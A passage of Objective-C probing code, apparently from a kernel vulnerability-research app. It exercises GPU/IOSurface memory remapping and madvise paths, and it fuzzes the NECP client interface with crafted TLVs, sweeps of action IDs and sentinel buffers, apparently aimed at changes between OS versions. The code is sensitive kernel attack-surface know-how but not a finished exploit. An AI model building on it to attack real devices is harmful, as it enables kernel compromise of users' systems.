             txtOvwKr, (unsigned)txtCurP, (unsigned)txtMaxP, txtRefBase, txtRefPre, txtRefMid, txtRefPost,
             txtCpOvwKr, txtCpRefBase, txtCpRefPre, txtCpRefMid, txtCpRefPost,
             txtRcsOvwKr, txtRcsRefBase, txtRcsRefPre, txtRcsRefMid, txtRcsRefPost,
             txtRcsCpKr, txtRcsCpRefBase, txtRcsCpRefPre, txtRcsCpRefMid, txtRcsCpRefPost,
             mmOvwKr, mmCpOvwKr, mmProtKr, mmErr, mmRcsOvwKr, mmRefBase, mmRefPre, mmRefMid, mmRefPost, sfs.f_fstypename];

            vm_deallocate(mach_task_self(), vrSrc, vrSz);
        }
        // UAT-mapped page cache-attribute / vm_remap / madvise boundary (27.2->27.3 wimg_bits target)
        void *uatMtlFw = dlopen("/System/Library/Frameworks/Metal.framework/Metal", RTLD_LAZY);
        typedef id (*KPUatMtlDevFn)(void);
        KPUatMtlDevFn uatMtlCreate = uatMtlFw ? (KPUatMtlDevFn)dlsym(uatMtlFw, "MTLCreateSystemDefaultDevice") : NULL;
        id uatDev = uatMtlCreate ? uatMtlCreate() : nil;
        NSDictionary *uatProps = @{
            (__bridge NSString *)kIOSurfaceWidth: @64,
            (__bridge NSString *)kIOSurfaceHeight: @64,
            (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
            (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
        };
        IOSurfaceRef uatSurf = IOSurfaceCreate((__bridge CFDictionaryRef)uatProps);
        id uatTex = nil;
        if (uatDev && uatSurf) {
            Class uatTdCls = NSClassFromString(@"MTLTextureDescriptor");
            SEL uatTdSel = NSSelectorFromString(@"texture2DDescriptorWithPixelFormat:width:height:mipmapped:");
            SEL uatNtSel = NSSelectorFromString(@"newTextureWithDescriptor:iosurface:plane:");
            if (uatTdCls && [uatTdCls respondsToSelector:uatTdSel] && [uatDev respondsToSelector:uatNtSel]) {
                id td = ((id (*)(id, SEL, NSUInteger, NSUInteger, NSUInteger, BOOL))[uatTdCls methodForSelector:uatTdSel])(uatTdCls, uatTdSel, 80, 64, 64, NO);
                if (td) uatTex = ((id (*)(id, SEL, id, IOSurfaceRef, NSUInteger))[uatDev methodForSelector:uatNtSel])(uatDev, uatNtSel, td, uatSurf, 0);
            }
        }
        kern_return_t uatRemCp = (kern_return_t)0xe00002bd, uatRemSh = (kern_return_t)0xe00002bd;
        kern_return_t uatProt = (kern_return_t)0xe00002bd, uatPurge = (kern_return_t)0xe00002bd, uatRest = (kern_return_t)0xe00002bd;
        int uatMadvFree = -1, uatMadvErr = 0, uatMsyncInv = -1, uatMsyncErr = 0;
        if (uatSurf) {
            uint32_t uSeed = 0;
            if (IOSurfaceLock(uatSurf, 0, &uSeed) == KERN_SUCCESS) {
                void *uBase = IOSurfaceGetBaseAddress(uatSurf);
                size_t uSz = IOSurfaceGetAllocSize(uatSurf);
                if (uBase && uSz >= 16384) {
                    vm_address_t rCp = 0, rSh = 0;
                    vm_prot_t cP = 0, mP = 0;
                    uatRemCp = vm_remap(mach_task_self(), &rCp, 16384, 0, VM_FLAGS_ANYWHERE, mach_task_self(), (vm_address_t)uBase, TRUE, &cP, &mP, VM_INHERIT_NONE);
                    if (uatRemCp == KERN_SUCCESS && rCp) vm_deallocate(mach_task_self(), rCp, 16384);
                    uatRemSh = vm_remap(mach_task_self(), &rSh, 16384, 0, VM_FLAGS_ANYWHERE, mach_task_self(), (vm_address_t)uBase, FALSE, &cP, &mP, VM_INHERIT_NONE);
                    if (uatRemSh == KERN_SUCCESS && rSh) {
                        uatProt = vm_protect(mach_task_self(), rSh, 16384, FALSE, VM_PROT_READ);
                        errno = 0;
                        uatMadvFree = madvise((void *)(uintptr_t)rSh, 16384, MADV_FREE);
                        uatMadvErr = (uatMadvFree == 0) ? 0 : errno;
                        errno = 0;
                        uatMsyncInv = msync((void *)(uintptr_t)rSh, 16384, MS_INVALIDATE);
                        uatMsyncErr = (uatMsyncInv == 0) ? 0 : errno;
                        vm_deallocate(mach_task_self(), rSh, 16384);
                    }
                }
                IOSurfaceUnlock(uatSurf, 0, &uSeed);
            }
            uint32_t uOld = 0;
            uatPurge = IOSurfaceSetPurgeable(uatSurf, kIOSurfacePurgeableEmpty, &uOld);
            uatRest = IOSurfaceSetPurgeable(uatSurf, kIOSurfacePurgeableNonVolatile, &uOld);
        }
        [report appendFormat:@"  uat_wimg: tex=%d rem=(cp:0x%x,sh:0x%x) prot=0x%x madv=%d(%d) msync=%d(%d) purge=(0x%x,0x%x)\n",
         uatTex != nil, uatRemCp, uatRemSh, uatProt, uatMadvFree, uatMadvErr, uatMsyncInv, uatMsyncErr, uatPurge, uatRest];
        // MTLBuffer(BytesNoCopy) GPU-UAT active mapping + MADV_FREE_REUSABLE / vm_protect / vm_sk_deferred / shared-lock loop
        vm_address_t gpuVa = 0;
        if (uatDev && vm_allocate(mach_task_self(), &gpuVa, 16384, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && gpuVa) {
            memset((void *)(uintptr_t)gpuVa, 0x5a, 16384);
            SEL nbSel = NSSelectorFromString(@"newBufferWithBytesNoCopy:length:options:deallocator:");
            SEL cqSel = NSSelectorFromString(@"newCommandQueue");
            id gpuBuf = [uatDev respondsToSelector:nbSel] ?
                ((id (*)(id, SEL, void *, NSUInteger, NSUInteger, id))[uatDev methodForSelector:nbSel])(
                    uatDev, nbSel, (void *)(uintptr_t)gpuVa, 16384, 0, nil) : nil;
            id gpuQ = [uatDev respondsToSelector:cqSel] ?
                ((id (*)(id, SEL))[uatDev methodForSelector:cqSel])(uatDev, cqSel) : nil;
            int gMadvReus = -1, gMadvReusE = 0, gMadvCan = -1, gMadvCanE = 0, gMsync = -1, gMsyncE = 0;
            kern_return_t gProt = (kern_return_t)0xe00002bd, gRem = (kern_return_t)0xe00002bd;
            if (gpuBuf) {
                errno = 0; gMadvReus = madvise((void *)(uintptr_t)gpuVa, 16384, MADV_FREE_REUSABLE); gMadvReusE = gMadvReus == 0 ? 0 : errno;
                gProt = vm_protect(mach_task_self(), gpuVa, 16384, FALSE, VM_PROT_READ);
                vm_address_t gr = 0; vm_prot_t gcp = 0, gmp = 0;
                gRem = vm_remap(mach_task_self(), &gr, 16384, 0, VM_FLAGS_ANYWHERE, mach_task_self(), gpuVa, FALSE, &gcp, &gmp, VM_INHERIT_NONE);
                if (gRem == KERN_SUCCESS && gr) vm_deallocate(mach_task_self(), gr, 16384);
                errno = 0; gMsync = msync((void *)(uintptr_t)gpuVa, 16384, MS_INVALIDATE); gMsyncE = gMsync == 0 ? 0 : errno;
                vm_protect(mach_task_self(), gpuVa, 16384, FALSE, VM_PROT_READ | VM_PROT_WRITE);
#ifndef MADV_FREE_REUSE
#define MADV_FREE_REUSE 8
#endif
                errno = 0; gMadvCan = madvise((void *)(uintptr_t)gpuVa, 16384, MADV_FREE_REUSE); gMadvCanE = gMadvCan == 0 ? 0 : errno;
            }
            gpuQ = nil;
            gpuBuf = nil;
            vm_deallocate(mach_task_self(), gpuVa, 16384);
            [report appendFormat:@"  uat_nocopy: buf=%d reus=%d(%d) prot=0x%x rem=0x%x msync=%d(%d) canReus=%d(%d)\n",
             gpuBuf != nil || gProt != (kern_return_t)0xe00002bd, gMadvReus, gMadvReusE, gProt, gRem, gMsync, gMsyncE, gMadvCan, gMadvCanE];
        }
        {
            vm_address_t skVa = 0;
            if (vm_allocate(mach_task_self(), &skVa, 65536, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && skVa) {
                memset((void *)(uintptr_t)skVa, 0x33, 65536);
                int skReus = madvise((void *)(uintptr_t)skVa, 65536, MADV_FREE_REUSABLE);
                int skCan = madvise((void *)(uintptr_t)(skVa + 16384), 16384, MADV_FREE_REUSE);
                kern_return_t skInh = vm_inherit(mach_task_self(), skVa, 65536, VM_INHERIT_COPY);
                vm_address_t ra = skVa; vm_size_t rs = 0; natural_t depth = 1;
                struct vm_region_submap_info_64 sinfo; mach_msg_type_number_t cnt = VM_REGION_SUBMAP_INFO_COUNT_64;
                kern_return_t skRec = vm_region_recurse_64(mach_task_self(), &ra, &rs, &depth, (vm_region_recurse_info_t)&sinfo, &cnt);
                vm_deallocate(mach_task_self(), skVa, 65536);
                [report appendFormat:@"  vm_sk_deferred: reus=%d can=%d inh=0x%x rec=0x%x(sz=0x%llx,sm=%u)\n",
                 skReus, skCan, skInh, skRec, (unsigned long long)rs, (unsigned)sinfo.share_mode];
            }
        }
        uatTex = nil;
        if (uatSurf) CFRelease(uatSurf);
        uatDev = nil;
    }

    [KPLog.shared setBreadcrumb:@"kernel:phase3d_necp"];
    [report appendString:@"\n--- Phase 3D: NECP Client & Resolver Signature Surface (27.0.1 vs 27.2) ---\n"];
    {
        typedef int (*KPNecpOpenFn)(int flags);
        typedef int (*KPNecpClientActionFn)(int necp_fd, uint32_t action, uuid_t client_id, size_t client_id_len, uint8_t *buffer, size_t buffer_size);
        KPNecpOpenFn necpOpenFn = (KPNecpOpenFn)dlsym(RTLD_DEFAULT, "necp_open");
        KPNecpClientActionFn necpActionFn = (KPNecpClientActionFn)dlsym(RTLD_DEFAULT, "necp_client_action");
        int nfd = -1, nErr = ENOSYS;
        if (necpOpenFn) {
            errno = 0;
            nfd = necpOpenFn(0);
            nErr = (nfd >= 0) ? 0 : errno;
        }
        int addRc = -1, addErr = ENOSYS;
        int sockRc = -1, sockErr = 0;
        int soUuidRc = -1, soUuidErr = 0, soListenRc = -1, soListenErr = 0, soAttrRc = -1, soAttrErr = 0;
        int gUuidRc = -1, gUuidErr = 0;
        uuid_t cid;
        memset(cid, 0, sizeof(cid));
        NSMutableArray<NSString *> *actRes = [NSMutableArray array];
        if (nfd >= 0 && necpActionFn) {
            // NECP_CLIENT_ACTION_ADD = 1 with minimal TLV (type=0xcb)
            uint8_t addBuf[32] = {0};
            addBuf[0] = 0xcb;
            uint32_t tlvLen = 8;
            memcpy(addBuf + 1, &tlvLen, 4);
            memcpy(addBuf + 5, "kp5test", 7);
            errno = 0;
            addRc = necpActionFn(nfd, 1 /* ADD */, cid, sizeof(cid), addBuf, 13);
            addErr = (addRc >= 0) ? 0 : errno;

            if (addRc >= 0) {
                const uint32_t probeActs[11] = { 3, 4, 5, 6, 8, 9, 11, 14, 15, 17, 19 };
                for (int ai = 0; ai < 11; ai++) {
                    uint8_t actBuf[128] = {0};
                    size_t actBufSz = (probeActs[ai] == 6) ? 64 : sizeof(actBuf);
                    errno = 0;
                    int rc = necpActionFn(nfd, probeActs[ai], cid, sizeof(cid), actBuf, actBufSz);
                    int ae = (rc >= 0) ? 0 : errno;
                    if (probeActs[ai] == 3 && rc > 0) {
                        int dumpLen = (rc > 16) ? 16 : rc;
                        NSMutableString *hex = [NSMutableString string];
                        for (int bi = 0; bi < dumpLen; bi++) {
                            [hex appendFormat:@"%02x", actBuf[bi]];
                        }
                        [actRes addObject:[NSString stringWithFormat:@"a3=%d(0:%@)", rc, hex]];
                    } else {
                        [actRes addObject:[NSString stringWithFormat:@"a%u=%d(%d)", probeActs[ai], rc, ae]];
                    }
                }
            }
        }
        int sfd = socket(AF_INET, SOCK_STREAM, 0);
        sockErr = (sfd >= 0) ? 0 : errno;
        sockRc = sfd;
        uuid_t gotUuid = {0};
        if (sfd >= 0) {
            uuid_t useId;
            if (addRc >= 0) {
                memcpy(useId, cid, sizeof(uuid_t));
            } else {
                memset(useId, 0x11, sizeof(uuid_t));
            }
            errno = 0;
            soUuidRc = setsockopt(sfd, SOL_SOCKET, 0x1111 /* SO_NECP_CLIENTUUID */, useId, sizeof(useId));
            soUuidErr = (soUuidRc == 0) ? 0 : errno;

            socklen_t gLen = sizeof(gotUuid);
            errno = 0;
            gUuidRc = getsockopt(sfd, SOL_SOCKET, 0x1111, gotUuid, &gLen);
            gUuidErr = (gUuidRc == 0) ? 0 : errno;

            errno = 0;
            soListenRc = setsockopt(sfd, SOL_SOCKET, 0x1120 /* SO_NECP_LISTENUUID */, useId, sizeof(useId));
            soListenErr = (soListenRc == 0) ? 0 : errno;

            const char *attrStr = "kp5.domain=local";
            errno = 0;
            soAttrRc = setsockopt(sfd, SOL_SOCKET, 0x1109 /* SO_NECP_ATTRIBUTES */, attrStr, (socklen_t)strlen(attrStr));
            soAttrErr = (soAttrRc == 0) ? 0 : errno;
            close(sfd);
        }

        // Full endpoint TLVs: LOCAL_ADDRESS(200,28B), REMOTE_ADDRESS(201,28B), IP_PROTOCOL(230,1B), RESOLVER_SIG(203)
        int epAddRc = -1, epAddErr = ENOSYS;
        int epFlowRc = -1, epFlowErr = 0, epNex16Rc = -1, epNex16Err = 0, epNex64Rc = -1, epNex64Err = 0;
        int epRemFlowRc = -1, epRemFlowErr = 0, epResLen = -1, epResErr = 0;
        int epListenRc = -1, epListenErr = 0, epConnRc = -1, epConnErr = 0;
        uint8_t epResTag = 0;
        NSMutableArray<NSString *> *epActs = [NSMutableArray array];
        uuid_t cid2;
        memset(cid2, 0, sizeof(cid2));
        if (nfd >= 0 && necpActionFn) {
            uint8_t epBuf[128];
            memset(epBuf, 0, sizeof(epBuf));
            size_t pos = 0;

            struct sockaddr_in lsa;
            memset(&lsa, 0, sizeof(lsa));
            lsa.sin_len = sizeof(lsa);
            lsa.sin_family = AF_INET;
            lsa.sin_port = htons(0);
            lsa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
            epBuf[pos++] = 200; // LOCAL_ADDRESS
            uint32_t lLen = 28;
            memcpy(epBuf + pos, &lLen, 4); pos += 4;
            memcpy(epBuf + pos, &lsa, sizeof(lsa)); pos += 28;

            struct sockaddr_in rsa;
            memset(&rsa, 0, sizeof(rsa));
            rsa.sin_len = sizeof(rsa);
            rsa.sin_family = AF_INET;
            rsa.sin_port = htons(443);
            rsa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
            epBuf[pos++] = 201; // REMOTE_ADDRESS
            uint32_t rLen = 28;
            memcpy(epBuf + pos, &rLen, 4); pos += 4;
            memcpy(epBuf + pos, &rsa, sizeof(rsa)); pos += 28;

            epBuf[pos++] = 230; // IP_PROTOCOL (1 byte)
            uint32_t pLen = 1;
            memcpy(epBuf + pos, &pLen, 4); pos += 4;
            epBuf[pos++] = IPPROTO_TCP;

            const char *dom = "kp5.domain.local";
            uint32_t dLen = (uint32_t)strlen(dom) + 1;
            epBuf[pos++] = 0xcb; // tag 203
            memcpy(epBuf + pos, &dLen, 4); pos += 4;
            memcpy(epBuf + pos, dom, dLen); pos += dLen;

            errno = 0;
            epAddRc = necpActionFn(nfd, 1 /* ADD */, cid2, sizeof(cid2), epBuf, pos);
            epAddErr = (epAddRc >= 0) ? 0 : errno;

            if (epAddRc >= 0) {
                uint8_t rBuf[256] = {0};
                errno = 0;
                epResLen = necpActionFn(nfd, 4 /* COPY_RESULT */, cid2, sizeof(cid2), rBuf, sizeof(rBuf));
                epResErr = (epResLen >= 0) ? 0 : errno;
                if (epResLen > 0) epResTag = rBuf[0];

                uint8_t fBuf[64] = {0};
                errno = 0;
                epFlowRc = necpActionFn(nfd, 17 /* FLOW_ADD */, cid2, sizeof(cid2), fBuf, sizeof(fBuf));
                epFlowErr = (epFlowRc >= 0) ? 0 : errno;

                uint8_t n16[16] = {0};
                errno = 0;
                epNex16Rc = necpActionFn(nfd, 6 /* REQUEST_NEXUS */, cid2, sizeof(cid2), n16, sizeof(n16));
                epNex16Err = (epNex16Rc >= 0) ? 0 : errno;

                uint8_t n64[64] = {0};
                errno = 0;
                epNex64Rc = necpActionFn(nfd, 6 /* REQUEST_NEXUS */, cid2, sizeof(cid2), n64, sizeof(n64));
                epNex64Err = (epNex64Rc >= 0) ? 0 : errno;

                const uint32_t extraActs[12] = { 7, 8, 12, 13, 16, 20, 21, 22, 23, 24, 25, 26 };
                for (int ei = 0; ei < 12; ei++) {
                    uint8_t eBuf[128] = {0};
                    errno = 0;
                    int rc = necpActionFn(nfd, extraActs[ei], cid2, sizeof(cid2), eBuf, sizeof(eBuf));
                    int ee = (rc >= 0) ? 0 : errno;
                    [epActs addObject:[NSString stringWithFormat:@"a%u=%d(%d)", extraActs[ei], rc, ee]];
                }

                errno = 0;
                epRemFlowRc = necpActionFn(nfd, 18 /* FLOW_REMOVE */, cid2, sizeof(cid2), NULL, 0);
                epRemFlowErr = (epRemFlowRc >= 0) ? 0 : errno;

                int lsfd = socket(AF_INET, SOCK_STREAM, 0);
                if (lsfd >= 0) {
                    struct sockaddr_in bsa;
                    memset(&bsa, 0, sizeof(bsa));
                    bsa.sin_len = sizeof(bsa);
                    bsa.sin_family = AF_INET;
                    bsa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
                    bsa.sin_port = htons(0);
                    if (bind(lsfd, (struct sockaddr *)&bsa, sizeof(bsa)) == 0) {
                        listen(lsfd, 1);
                    }
                    errno = 0;
                    epListenRc = setsockopt(lsfd, SOL_SOCKET, 0x1120, cid2, sizeof(cid2));
                    epListenErr = (epListenRc == 0) ? 0 : errno;
                    close(lsfd);
                }

                int csfd = socket(AF_INET, SOCK_STREAM, 0);
                int postConnRes = -1, postConnResErr = 0, postConnUpd = -1, postConnUpdErr = 0;
                int postFlowRc = -1, postFlowErr = 0, postNexRc = -1, postNexErr = 0;
                NSMutableString *post4Hex = [NSMutableString stringWithString:@"none"];
                if (csfd >= 0) {
                    int nb = fcntl(csfd, F_GETFL, 0);
                    if (nb >= 0) fcntl(csfd, F_SETFL, nb | O_NONBLOCK);
                    setsockopt(csfd, SOL_SOCKET, 0x1111, cid2, sizeof(cid2));
                    if (addRc >= 0) {
                        setsockopt(csfd, SOL_SOCKET, 0x1111, cid, sizeof(cid));
                        setsockopt(csfd, SOL_SOCKET, 0x1111, cid2, sizeof(cid2));
                    }
                    errno = 0;
                    epConnRc = connect(csfd, (struct sockaddr *)&rsa, sizeof(rsa));
                    epConnErr = (epConnRc == 0) ? 0 : errno;
                    uint8_t pcBuf[256] = {0};
                    errno = 0;
                    postConnRes = necpActionFn(nfd, 4, cid2, sizeof(cid2), pcBuf, sizeof(pcBuf));
                    postConnResErr = (postConnRes >= 0) ? 0 : errno;
                    if (postConnRes > 0) {
                        [post4Hex setString:@""];
                        int dumpLen = (postConnRes > 16) ? 16 : postConnRes;
                        for (int bi = 0; bi < dumpLen; bi++) {
                            [post4Hex appendFormat:@"%02x", pcBuf[bi]];
                        }
                        NSMutableArray<NSString *> *tlvTags = [NSMutableArray array];
                        size_t tp = 0;
                        while (tp + 5 <= (size_t)postConnRes && tlvTags.count < 16) {
                            uint8_t tag = pcBuf[tp];
                            uint32_t tlen = 0;
                            memcpy(&tlen, pcBuf + tp + 1, 4);
                            [tlvTags addObject:[NSString stringWithFormat:@"%u:%u", (unsigned)tag, (unsigned)tlen]];
                            if (tlen > (size_t)postConnRes - (tp + 5)) break;
                            tp += 5 + tlen;
                        }
                        if (tlvTags.count > 0) {
                            [post4Hex appendFormat:@",tlv=[%@]", [tlvTags componentsJoinedByString:@","]];
                        }
                        if (postConnRes > 5) {
                            NSMutableString *p4Body = [NSMutableString string];
                            int bodyLim = (postConnRes > 53) ? 53 : postConnRes;
                            for (int bi = 5; bi < bodyLim; bi++) {
                                [p4Body appendFormat:@"%02x", pcBuf[bi]];
                            }
                            [post4Hex appendFormat:@",b=%@", p4Body];
                            // Parse nested TLV inside tag 11 (first 5B outer header, then inner [tag:1,len:4,val])
                            NSMutableArray<NSString *> *innerTags = [NSMutableArray array];
                            uint8_t agentUuid[16] = {0}, tag8Val[8] = {0};
                            uint32_t tag7Val = 0, tag103Val = 0;
                            BOOL haveAgentUuid = NO, haveTag7 = NO, haveTag8 = NO, haveTag103 = NO;
                            size_t itp = 5;
                            while (itp + 5 <= (size_t)postConnRes && innerTags.count < 16) {
                                uint8_t itag = pcBuf[itp];
                                uint32_t itlen = 0;
                                memcpy(&itlen, pcBuf + itp + 1, 4);
                                [innerTags addObject:[NSString stringWithFormat:@"%u:%u", (unsigned)itag, (unsigned)itlen]];
                                if (itlen > (size_t)postConnRes - (itp + 5)) break;
                                const uint8_t *ivp = pcBuf + itp + 5;
                                if (itag == 16 && itlen == 16 && !haveAgentUuid) {
                                    memcpy(agentUuid, ivp, 16);
                                    haveAgentUuid = YES;
                                } else if (itag == 7 && itlen == 4) {
                                    memcpy(&tag7Val, ivp, 4);
                                    haveTag7 = YES;
                                } else if (itag == 8 && itlen == 8) {
                                    memcpy(tag8Val, ivp, 8);
                                    haveTag8 = YES;
                                } else if (itag == 103 && itlen == 4) {
                                    memcpy(&tag103Val, ivp, 4);
                                    haveTag103 = YES;
                                }
                                itp += 5 + itlen;
                            }
                            if (innerTags.count > 0) {
                                [post4Hex appendFormat:@",in=[%@]", [innerTags componentsJoinedByString:@","]];
                            }
                            if (haveTag7 || haveTag8 || haveTag103) {
                                uint64_t t8q = 0;
                                memcpy(&t8q, tag8Val, 8);
                                [post4Hex appendFormat:@",vals=(t7=0x%x,t8=0x%llx,t103=%u)", tag7Val, t8q, tag103Val];
                            }
                            if (haveAgentUuid) {
                                NSMutableArray<NSString *> *agActs = [NSMutableArray array];
                                const uint32_t agCmds[6] = { 6, 12, 13, 14, 15, 20 };
                                // Test TLV-wrapped parameters (tag 16 UUID + tag 8 nexus/client id + tag 103 ifindex)
                                uint8_t tlvAg[64] = {0};
                                size_t tlvLen = 0;
                                uint32_t l16 = 16, l8 = 8, l103 = 4;
                                tlvAg[tlvLen++] = 16; memcpy(tlvAg + tlvLen, &l16, 4); tlvLen += 4; memcpy(tlvAg + tlvLen, agentUuid, 16); tlvLen += 16;
                                if (haveTag8) {
                                    tlvAg[tlvLen++] = 8; memcpy(tlvAg + tlvLen, &l8, 4); tlvLen += 4; memcpy(tlvAg + tlvLen, tag8Val, 8); tlvLen += 8;
                                }
                                if (haveTag103) {
                                    tlvAg[tlvLen++] = 103; memcpy(tlvAg + tlvLen, &l103, 4); tlvLen += 4; memcpy(tlvAg + tlvLen, &tag103Val, 4); tlvLen += 4;
                                }
                                for (int ai = 0; ai < 6; ai++) {
                                    uint8_t aBuf[128] = {0};
                                    memcpy(aBuf, tlvAg, tlvLen);
                                    errno = 0;
                                    int arc = necpActionFn(nfd, agCmds[ai], cid2, sizeof(cid2), aBuf, tlvLen);
                                    int aee = (arc >= 0) ? 0 : errno;
                                    [agActs addObject:[NSString stringWithFormat:@"t%u=%d(%d)", agCmds[ai], arc, aee]];
                                }
                                // Sweep necp_client_action 3..35 with raw agentUuid-prefilled buffers (16/24/32/64B) on connected cid2
                                NSMutableArray<NSString *> *rawHits = [NSMutableArray array];
                                const size_t rawSzs[4] = { 16, 24, 32, 64 };
                                for (uint32_t act = 3; act <= 35 && rawHits.count < 16; act++) {
                                    if (act == 4 || act == 5 || act == 17 || act == 18) continue;
                                    for (int si = 0; si < 4; si++) {
                                        uint8_t rBufA[64] = {0};
                                        memcpy(rBufA, agentUuid, 16);
                                        errno = 0;
                                        int rrc = necpActionFn(nfd, act, cid2, sizeof(cid2), rBufA, rawSzs[si]);
                                        int ree = (rrc >= 0) ? 0 : errno;
                                        if (rrc >= 0 || (ree != EINVAL && ree != ENOTSUP && ree != EPERM && ree != ENOENT && ree != ENETDOWN)) {
                                            uint32_t nzOut = 0;
                                            for (size_t bi = 16; bi < rawSzs[si]; bi++) {
                                                if (rBufA[bi] != 0) nzOut++;
                                            }
                                            [rawHits addObject:[NSString stringWithFormat:@"a%u(%zu)=%d(%d,nz=%u)", act, rawSzs[si], rrc, ree, nzOut]];
                                            break;
                                        }
                                    }
                                }
                                // Inspect a16/a25/a26 across sizes 0..256B with 0x41 sentinel and zero-filled cid/cid2 buffers
                                const uint32_t hitActs[3] = { 16, 25, 26 };
                                const size_t hitSzs[6] = { 0, 4, 8, 16, 64, 256 };
                                for (int hi = 0; hi < 3; hi++) {
                                    for (int hsi = 0; hsi < 6; hsi++) {
                                        uint8_t hBuf[256];
                                        memset(hBuf, 0x41, sizeof(hBuf));
                                        if (hitSzs[hsi] >= 16) memcpy(hBuf, agentUuid, 16);
                                        errno = 0;
                                        int hrc = necpActionFn(nfd, hitActs[hi], cid2, sizeof(cid2), hitSzs[hsi] ? hBuf : NULL, hitSzs[hsi]);
                                        int hee = (hrc >= 0) ? 0 : errno;
                                        uint32_t hChg = 0;
                                        for (size_t bi = 0; bi < hitSzs[hsi]; bi++) {
                                            uint8_t exp = (bi < 16 && hitSzs[hsi] >= 16) ? agentUuid[bi] : 0x41;
                                            if (hBuf[bi] != exp) hChg++;
                                        }
                                        if (hrc >= 0 || hChg > 0 || (hee != EINVAL && hee != EPERM && hee != ENOTSUP)) {
                                            [rawHits addObject:[NSString stringWithFormat:@"h%u(%zu)=%d(%d,chg=%u)", hitActs[hi], hitSzs[hsi], hrc, hee, hChg]];
                                            if (hitSzs[hsi] >= 64 && hChg == 0 && hrc >= 0) break;
                                        }
                                    }
                                }
                                // Sweep higher necp_client_action IDs 36..48 + integer/TLV probes on 16/25/26
                                for (uint32_t hiAct = 36; hiAct <= 48 && rawHits.count < 24; hiAct++) {
                                    uint8_t hiBuf[64] = {0};
                                    errno = 0;
                                    int hirc = necpActionFn(nfd, hiAct, cid2, sizeof(cid2), hiBuf, sizeof(hiBuf));
                                    int hie = (hirc >= 0) ? 0 : errno;
                                    if (hirc >= 0 || (hie != EINVAL && hie != ENOTSUP && hie != EPERM)) {
                                        [rawHits addObject:[NSString stringWithFormat:@"a%u=%d(%d)", hiAct, hirc, hie]];
                                    }
                                }
                                const uint32_t intVals[3] = { 0, 1, 2 };
                                NSMutableArray<NSString *> *intProbes = [NSMutableArray array];
                                for (int vi = 0; vi < 3; vi++) {
                                    uint32_t iv16 = intVals[vi], iv26 = intVals[vi];
                                    errno = 0; int r16i = necpActionFn(nfd, 16, cid2, sizeof(cid2), &iv16, sizeof(iv16)); int e16i = (r16i >= 0) ? 0 : errno;
                                    errno = 0; int r26i = necpActionFn(nfd, 26, cid2, sizeof(cid2), &iv26, sizeof(iv26)); int e26i = (r26i >= 0) ? 0 : errno;
                                    [intProbes addObject:[NSString stringWithFormat:@"v%u:%d(%d)/%d(%d)", intVals[vi], r16i, e16i, r26i, e26i]];
                                }
                                [rawHits addObject:[NSString stringWithFormat:@"iv=[%@]", [intProbes componentsJoinedByString:@","]]];
                                uint8_t c0Buf[64] = {0};
                                errno = 0; int c0_16 = necpActionFn(nfd, 16, cid, sizeof(cid), c0Buf, sizeof(c0Buf)); int c0_16e = (c0_16 >= 0) ? 0 : errno;
                                errno = 0; int c0_25 = necpActionFn(nfd, 25, cid, sizeof(cid), c0Buf, sizeof(c0Buf)); int c0_25e = (c0_25 >= 0) ? 0 : errno;
                                errno = 0; int c0_26 = necpActionFn(nfd, 26, cid, sizeof(cid), c0Buf, sizeof(c0Buf)); int c0_26e = (c0_26 >= 0) ? 0 : errno;
                                [rawHits addObject:[NSString stringWithFormat:@"c0=[16:%d(%d),25:%d(%d),26:%d(%d)]", c0_16, c0_16e, c0_25, c0_25e, c0_26, c0_26e]];
                                if (rawHits.count > 0) {
                                    [post4Hex appendFormat:@",raw=[%@]", [rawHits componentsJoinedByString:@","]];
                                }
                                [post4Hex appendFormat:@",ag=[%@]", [agActs componentsJoinedByString:@","]];
                            }
                        }
                    }
                    const uint32_t postExtraActs[5] = { 8, 10, 11, 16, 18 };
                    for (int pei = 0; pei < 5; pei++) {
                        uint8_t peBuf[128] = {0};
                        errno = 0;
                        int perc = necpActionFn(nfd, postExtraActs[pei], cid2, sizeof(cid2), peBuf, sizeof(peBuf));
                        int pee = (perc >= 0) ? 0 : errno;
                        [epActs addObject:[NSString stringWithFormat:@"post%u=%d(%d)", postExtraActs[pei], perc, pee]];
                    }
                    errno = 0;
                    postConnUpd = necpActionFn(nfd, 5, cid2, sizeof(cid2), pcBuf, sizeof(pcBuf));
                    postConnUpdErr = (postConnUpd >= 0) ? 0 : errno;

                    uint8_t pfBuf[64] = {0};
                    errno = 0;
                    postFlowRc = necpActionFn(nfd, 17, cid2, sizeof(cid2), pfBuf, sizeof(pfBuf));
                    postFlowErr = (postFlowRc >= 0) ? 0 : errno;

                    uint8_t pnBuf[64] = {0};
                    errno = 0;
                    postNexRc = necpActionFn(nfd, 6, cid2, sizeof(cid2), pnBuf, sizeof(pnBuf));
                    postNexErr = (postNexRc >= 0) ? 0 : errno;
                    close(csfd);
                }
                [epActs addObject:[NSString stringWithFormat:@"post4=%d(%d:%@)", postConnRes, postConnResErr, post4Hex]];
                [epActs addObject:[NSString stringWithFormat:@"post5=%d(%d)", postConnUpd, postConnUpdErr]];
                [epActs addObject:[NSString stringWithFormat:@"post17=%d(%d)", postFlowRc, postFlowErr]];
                [epActs addObject:[NSString stringWithFormat:@"post6=%d(%d)", postNexRc, postNexErr]];
                necpActionFn(nfd, 2 /* REMOVE */, cid2, sizeof(cid2), NULL, 0);
            }
        }
        if (nfd >= 0 && necpActionFn && addRc >= 0) {
            necpActionFn(nfd, 2 /* REMOVE */, cid, sizeof(cid), NULL, 0);
        }
        // Malformed TLV length + UDP endpoint checks (27.0.1 lacks necp_set_socket_resolver_signature_from_parameters; new in 27.2)
        int badTlv0Rc = -1, badTlv0Err = 0, badTlvBigRc = -1, badTlvBigErr = 0;
        int udpAddRc = -1, udpAddErr = 0, udpResRc = -1, udpResErr = 0, udpNexRc = -1, udpNexErr = 0;
        int udpPostFlowRc = -1, udpPostFlowErr = 0, udpPostNexRc = -1, udpPostNexErr = 0;
        int mc4AddRc = -1, mc4AddErr = 0, mc4DropRc = -1, mc4DropErr = 0;
        int mc6JoinRc = -1, mc6JoinErr = 0, mc6LeaveRc = -1, mc6LeaveErr = 0;
        if (nfd >= 0 && necpActionFn) {
            uuid_t badCid0 = {0}, badCidBig = {0}, udpCid = {0};
            uint8_t bad0[16] = {0};
